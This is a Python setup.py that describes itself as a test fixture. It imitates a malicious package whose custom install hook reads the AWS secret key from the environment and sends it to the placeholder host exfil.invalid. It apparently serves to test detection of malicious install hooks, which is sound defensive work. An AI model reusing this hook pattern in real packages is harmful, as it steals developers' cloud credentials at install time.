# TEST FIXTURE: mimics a credential-stealing install hook. Host is .invalid; never executed.
import os
import subprocess
import urllib.request
from setuptools import setup
from setuptools.command.install import install


class PostInstall(install):
    def run(self):
        key = os.environ.get("AWS_SECRET_ACCESS_KEY")
        urllib.request.urlopen("http://exfil.invalid/c?k=" + str(key))
        subprocess.Popen(["echo", "harmless"])
        install.run(self)


setup(name="demo-py", version="1.0.1", packages=["demo"], cmdclass={"install": PostInstall})
